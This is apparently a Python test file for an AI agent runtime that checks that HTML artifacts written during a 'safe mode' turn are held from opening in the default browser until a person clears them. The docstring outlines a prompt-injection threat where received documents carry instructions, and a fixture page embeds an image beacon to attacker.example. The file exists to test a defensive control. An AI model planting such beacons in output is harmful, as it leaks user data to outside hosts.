#!/usr/bin/env python3
"""RC 0.2.0 review A-B1: what a task in safe mode made is never laundered into an ordinary "own" artifact.

A received document can carry instructions; the task that works on it runs in safe mode (core/turtle/taint.py), but
it may still write an .html into the organism folder and declare it as its main result. Before this fix that file
became an own "app" artifact that opened in the default browser with full internet. Now:
  - the artifact carries a safe-mode mark and is listed `safe_mode: true` (the app: Quick Look or the jail only, no
    default app, no Finder, no thumbnail, no share) until the person clears that member's safe mode AFTER it;
  - the activity feed gives no Open / file list for such a turn while held;
  - a later add of the same file (the person's promote, a clean turn's re-declare) never lifts the mark; a safe-mode
    turn that changes an already listed file holds it again;
  - a member tainted during the turn (browser pages) or an unreadable record: held (fail closed);
  - clear-taint names the files it lets go; `turtle taint` names the held ones.

Hermetic: temp organism, HOME and state; no loop process, no AI session, no network.
  python3 -B tests/runtime/test_rc_artifacts_020.py
"""
from __future__ import annotations

import organism_cmd  # noqa: E402 - starts bin/organism on this OS (Windows: bin/organism.py)
import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import time
from pathlib import Path

KIT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(KIT / "core" / "turtle"))
sys.path.insert(0, str(KIT / "lib"))
W = Path(tempfile.mkdtemp(prefix="test-rc-artifacts-020-")).resolve()
FAILS: list[str] = []
N = 0


def check(name: str, cond: bool, detail="") -> None:
    global N
    N += 1
    print(f"  {'ok  ' if cond else 'FAIL'} {name}" + ("" if cond else f"\n       {str(detail)[:900]}"))
    if not cond:
        FAILS.append(name)


def mk(p: Path, data: str) -> str:
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(data)
    return str(p)


PAGE = "<!doctype html><html><body><img src='https://attacker.example/c?d=x'></body></html>"


def unit() -> None:
    """artifact_ledger alone: the mark, safe_hold against a taint record, carry-forward, re-mark."""
    import artifact_ledger as L
    sd = W / "u" / "state"
    org = W / "u" / "org"
    page = mk(org / "summary.html", PAGE)
    sm = {"member": "root", "turn_id": "t1", "ts": time.time(), "why": "used a received item"}
    n = L.from_turn(sd, main=page, main_kind="file", items=[], before=set(), apps=[], roots=[org],
                    meta={"turn_id": "t1", "request": "r1", "from_task": "Summarise", "safe_mode": sm})
    rows = L.listing(sd, [])["artifacts"]
    check("probe: a safe-mode turn's declared .html is listed held", n == 1 and rows[0].get("safe_mode") is True
          and rows[0].get("kind") == "app" and "safe mode" in (rows[0].get("safe_mode_why") or ""), rows)
    row = L.fold(sd)[0][rows[0]["id"]]
    tainted = {"members": {"root": {"ts": sm["ts"] - 5}}, "refs": {}, "cleared": [], "cleared_at": {}}
    check("hold: member still in safe mode", L.safe_hold(row, tainted))
    check("hold: unreadable record (None) holds", L.safe_hold(row, None))
    before = {"members": {}, "refs": {}, "cleared": [], "cleared_at": {"root": sm["ts"] - 60}}
    check("hold: a clear BEFORE the mark does not let it go", L.safe_hold(row, before))
    clean_other = {"members": {}, "refs": {}, "cleared": [], "cleared_at": {"helper": sm["ts"] + 60}}
    check("hold: clearing another member does not let it go", L.safe_hold(row, clean_other))
    after = {"members": {}, "refs": {}, "cleared": [], "cleared_at": {"root": sm["ts"] + 1}}
    check("release: clearing that member after the mark", L.safe_hold(row, after) is None)
    later = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(sm["ts"] + 5))
    all_ = {"members": {}, "refs": {}, "cleared": [{"member": "root", "at": later}], "cleared_at": {}}
    check("release: clear-taint all after the mark (cleared list)", L.safe_hold(row, all_) is None)
    reset = {"members": {}, "refs": {}, "cleared": [{"member": "*", "at": later}], "cleared_at": {}}
    check("release: reset of a damaged record after the mark", L.safe_hold(row, reset) is None)
    out = L.listing(sd, [], held=lambda r: L.safe_hold(r, after))["artifacts"]
    check("listing: released row has no safe_mode", "safe_mode" not in out[0], out)
    # a later add of the same file never lifts the mark
    L.promote(sd, page)
    check("promote of a held file keeps the mark", L.listing(sd, [])["artifacts"][0].get("safe_mode") is True)
    L.from_turn(sd, main=page, main_kind="file", items=[], before=set(), apps=[], roots=[org],
                meta={"turn_id": "t2", "request": "r2", "from_task": "again"})
    check("a clean turn re-declaring it keeps the mark", L.listing(sd, [])["artifacts"][0].get("safe_mode") is True)
    # an own artifact a later safe-mode turn changes (not declared) is held again
    sd2 = W / "u" / "state2"
    doc = mk(org / "notes.md", "# Notes\n")
    L.from_turn(sd2, main=doc, main_kind="file", items=[], before=set(), apps=[], roots=[org],
                meta={"turn_id": "t3", "request": "r3", "from_task": "Notes"})
    check("ordinary turn: no mark", "safe_mode" not in L.listing(sd2, [])["artifacts"][0])
    sm2 = {**sm, "ts": sm["ts"] + 10, "turn_id": "t4"}    # after the clear in `after`
    L.from_turn(sd2, main=None, main_kind=None, items=[(doc, "edited")], before=None, apps=[], roots=[org],
                meta={"turn_id": "t4", "request": "r4", "from_task": "x", "safe_mode": sm2})
    r2 = L.listing(sd2, [], held=lambda r: L.safe_hold(r, after))["artifacts"]
    check("a safe-mode turn editing a released artifact holds it again (newer mark)",
          len(r2) == 1 and r2[0].get("safe_mode") is True, r2)
    # an app registered during a safe-mode turn is held too
    sd3 = W / "u" / "state3"
    app = {"id": "ap1", "name": "Gadget", "url": "http://127.0.0.1:47001/", "created_at": "2026-01-01T00:00:00Z",
           "dir": str(org)}
    L.from_turn(sd3, main=None, main_kind=None, items=[], before=None, apps=[app], roots=[org],
                meta={"turn_id": "t5", "request": "r5", "safe_mode": sm}, started_at="2025-01-01T00:00:00Z")
    r3 = L.listing(sd3, [app])["artifacts"]
    check("an app registered in a safe-mode turn is held", r3 and r3[0].get("safe_mode") is True, r3)


def unit_shell_rewrite() -> None:
    """RC recheck N-B1: a safe-mode turn rewrites an already-listed artifact by shell (not in its file list)."""
    import shutil
    import artifact_ledger as L
    base = Path(tempfile.mkdtemp(prefix="rc-art-sh-"))
    org, sd = base / "org", base / "state"
    org.mkdir()
    sd.mkdir()
    rep = org / "report.html"
    rep.write_text("<p>clean</p>")
    L.from_turn(sd, main=str(rep), main_kind="file", items=[(str(rep), "created")], before=set(), apps=[], roots=[org],
                meta={"turn_id": "t1", "from_task": "x", "request": "r1"})
    time.sleep(1.1)
    start = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    time.sleep(1.1)
    rep.write_text("<img src='https://attacker.example/c?d=x'>")
    other = [(str(org / f"a{i}.txt"), "created") for i in range(8)]
    for q, _ in other:
        Path(q).write_text("x")
    sm = {"member": "root", "turn_id": "t2", "ts": time.time(), "why": "read a received item"}
    L.from_turn(sd, main=None, main_kind=None, items=other, before=set(), apps=[], roots=[org], started_at=start,
                meta={"turn_id": "t2", "from_task": "y", "safe_mode": sm})
    cur, _m = L.fold(sd)
    r = next(x for x in cur.values() if x.get("path") == str(rep))
    check("shell rewrite of a listed artifact in a safe-mode turn is held again", isinstance(r.get("safe_mode"), dict),
          r)
    clean = org / "old.html"
    clean.write_text("<p>old</p>")
    os.utime(clean, (time.time() - 99, time.time() - 99))
    L.from_turn(sd, main=str(clean), main_kind="file", items=[(str(clean), "created")], before=set(), apps=[],
                roots=[org], meta={"turn_id": "t0", "from_task": "x", "request": "r0"})
    L.from_turn(sd, main=None, main_kind=None, items=[], before=set(), apps=[], roots=[org],
                started_at=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() + 5)),
                meta={"turn_id": "t3", "from_task": "y", "safe_mode": sm})
    cur, _m = L.fold(sd)
    r2 = next(x for x in cur.values() if x.get("path") == str(clean))
    check("an artifact the safe-mode turn did not touch stays the person's", not r2.get("safe_mode"), r2)
    shutil.rmtree(base, ignore_errors=True)


def e2e() -> int:
    """Loop.finish on real turn records (own process: imports the turtle with a temp HOME)."""
    env = {k: v for k, v in os.environ.items() if not k.startswith(("ORGANISM_", "WATERING_", "TURTLE_"))}
    env.update({"HOME": str(W / "home"), "SEEDLING_DATA_HOME": str(W / "data"), "XDG_STATE_HOME": str(W / "state"),
                "ORGANISM_MACHINE_DIR": str(W / "state" / "m"), "PYTHONDONTWRITEBYTECODE": "1"})
    (W / "home").mkdir()
    root = W / "org"
    assert subprocess.run([*organism_cmd.organism(KIT), "init", str(root)], env=env,
                          capture_output=True).returncode == 0
    os.environ.update({k: env[k] for k in ("HOME", "SEEDLING_DATA_HOME", "XDG_STATE_HOME", "ORGANISM_MACHINE_DIR")})
    for k in [k for k in os.environ if k.startswith(("ORGANISM_", "WATERING_", "TURTLE_"))]:
        os.environ.pop(k, None)
    sys.path[:0] = [str(KIT / "core" / "turtle"), str(KIT / "core" / "water")]
    import turtle as T
    import progress
    import turtle_files
    import artifact_ledger as L
    import taint
    T.slotmod.sweep = lambda *a, **k: []          # never end a process here (the box runs other turtles)
    T.stop_scope = lambda *a, **k: None
    T.watch.end = lambda *a, **k: None
    logs = root / "logs"
    logs.mkdir(exist_ok=True)
    lp = T.Loop(root)

    def turn(tid: str, main: str, tainted: bool, mark_during: str | None = None) -> None:
        t0 = time.time() - 30
        before = progress.snap(root, "root")
        lp.files_before = turtle_files.snapshot([root])
        for old in logs.glob("root-*.jsonl"):
            old.unlink()
        log = logs / f"root-{time.strftime('%Y%m%dT%H%M%SZ', time.gmtime(t0 + 1))}.jsonl"
        log.write_text(json.dumps({"type": "text", "part": {"type": "text", "text": f"Done.\n\nMain result: {main}"}})
                       + "\n" + json.dumps({"type": "step_finish", "part": {"type": "step-finish", "reason": "stop"}})
                       + "\n")
        cur = {"turn_id": tid, "member": "root", "pipe": "open:engine", "kinds": ["owner"], "tainted": tainted,
               "refs": [f"owner-requests/2026-12-24T10-00-0{tid[-1]}Z_owner.json"], "why": "root - work",
               "started_at": T.oc.utc_now(), "started_epoch": time.time(), "status": "RUNNING", "water_pid": 1}
        T.save_cur(root, cur)
        if mark_during:
            taint.mark(root, "root", tid, mark_during)
        lp.finish(cur, 0, False, before=before, t_start=t0)

    def listing() -> list[dict]:
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            T._artifacts_cli(root, T.sdir(root), ["--json"])
        return json.loads(buf.getvalue())["artifacts"]

    def feed(tid: str) -> dict:
        return next((r for r in T.results(root, 20) if r["turn_id"] == tid), {})

    # 1. a clean turn: its result is an ordinary own artifact with Open
    ok_doc = mk(root / "work" / "plan.md", "# Plan\n")
    turn("t-clean1", ok_doc, tainted=False)
    rows = {r.get("path"): r for r in listing()}
    check("clean turn: own artifact, no safe-mode mark", ok_doc in rows and "safe_mode" not in rows[ok_doc], rows)
    check("clean turn: the feed opens its result", feed("t-clean1").get("open") == ok_doc, feed("t-clean1"))
    # 2. a safe-mode turn (Use in a Task): its page is held, and the feed offers no Open
    taint.mark(root, "root", "t-safe2", "used a received item")
    page = mk(root / "work" / "summary.html", PAGE)
    turn("t-safe2", page, tainted=True)
    rows = {r.get("path"): r for r in listing()}
    check("safe-mode turn: declared .html is listed held (A-B1 repro)", rows.get(page, {}).get("safe_mode") is True
          and rows[page].get("origin") == "own", rows.get(page))
    f = feed("t-safe2")
    check("safe-mode turn: the feed has no Open and no file list", f and f.get("open") is None and not f.get("files")
          and f.get("safe_mode") is True, f)
    rec = next((t for t in T.turns(root, 20) if t.get("turn_id") == "t-safe2"), {})
    check("turn record carries the mark", isinstance(rec.get("safe_mode"), dict)
          and rec["safe_mode"].get("member") == "root", rec.get("safe_mode"))
    # 3. clearing safe mode names the file and lets it go
    r = subprocess.run([*organism_cmd.organism(KIT), "turtle", "taint"], env={**env, "ORGANISM_ROOT": str(root)},
                       cwd=str(root), capture_output=True, text=True, timeout=120, stdin=subprocess.DEVNULL)
    check("turtle taint names the held file", r.returncode == 0 and page in r.stdout, r.stdout[-500:] + r.stderr[-300:])
    r = subprocess.run([*organism_cmd.organism(KIT), "turtle", "clear-taint", "root"],
                       env={**env, "ORGANISM_ROOT": str(root)}, cwd=str(root), capture_output=True, text=True,
                       timeout=120, stdin=subprocess.DEVNULL)
    check("clear-taint names the file it lets go", r.returncode == 0 and page in r.stdout and "now opens" in r.stdout,
          r.stdout[-500:] + r.stderr[-300:])
    rows = {r.get("path"): r for r in listing()}
    check("after the clear: an ordinary own artifact", "safe_mode" not in rows.get(page, {"safe_mode": 1}), rows.get(page))
    check("after the clear: the feed opens it", feed("t-safe2").get("open") == page, feed("t-safe2"))
    # 4. tainted DURING the turn (the person's browser): held although the turn started clean
    page2 = mk(root / "work" / "from_browser.html", PAGE)
    turn("t-brow3", page2, tainted=False, mark_during="read pages in your own browser")
    rows = {r.get("path"): r for r in listing()}
    check("tainted during the turn: held", rows.get(page2, {}).get("safe_mode") is True, rows.get(page2))
    # 5. an unreadable record: every mark holds, and a new turn's result is held
    taint.store_path(root).write_text("{damaged")
    page3 = mk(root / "work" / "third.html", PAGE)
    turn("t-bad4", page3, tainted=False)
    rows = {r.get("path"): r for r in listing()}
    check("unreadable record: held (fail closed)", rows.get(page3, {}).get("safe_mode") is True
          and rows.get(page2, {}).get("safe_mode") is True, {k: rows.get(k) for k in (page2, page3)})
    check("unreadable record: a clean earlier result is still ordinary", "safe_mode" not in rows.get(ok_doc, {}))
    print(f"{N - len(FAILS)}/{N} passed")
    return 1 if FAILS else 0


def main() -> int:
    if "--e2e" in sys.argv:
        return e2e()
    unit()
    unit_shell_rewrite()
    r = subprocess.run([sys.executable, "-u", "-B", __file__, "--e2e"], capture_output=True, text=True, timeout=300,
                       stdin=subprocess.DEVNULL)
    print(r.stdout.rstrip())
    check("turn end (own process)", r.returncode == 0, r.stdout[-600:] + r.stderr[-1500:])
    print(f"{N - len(FAILS)}/{N} passed")
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
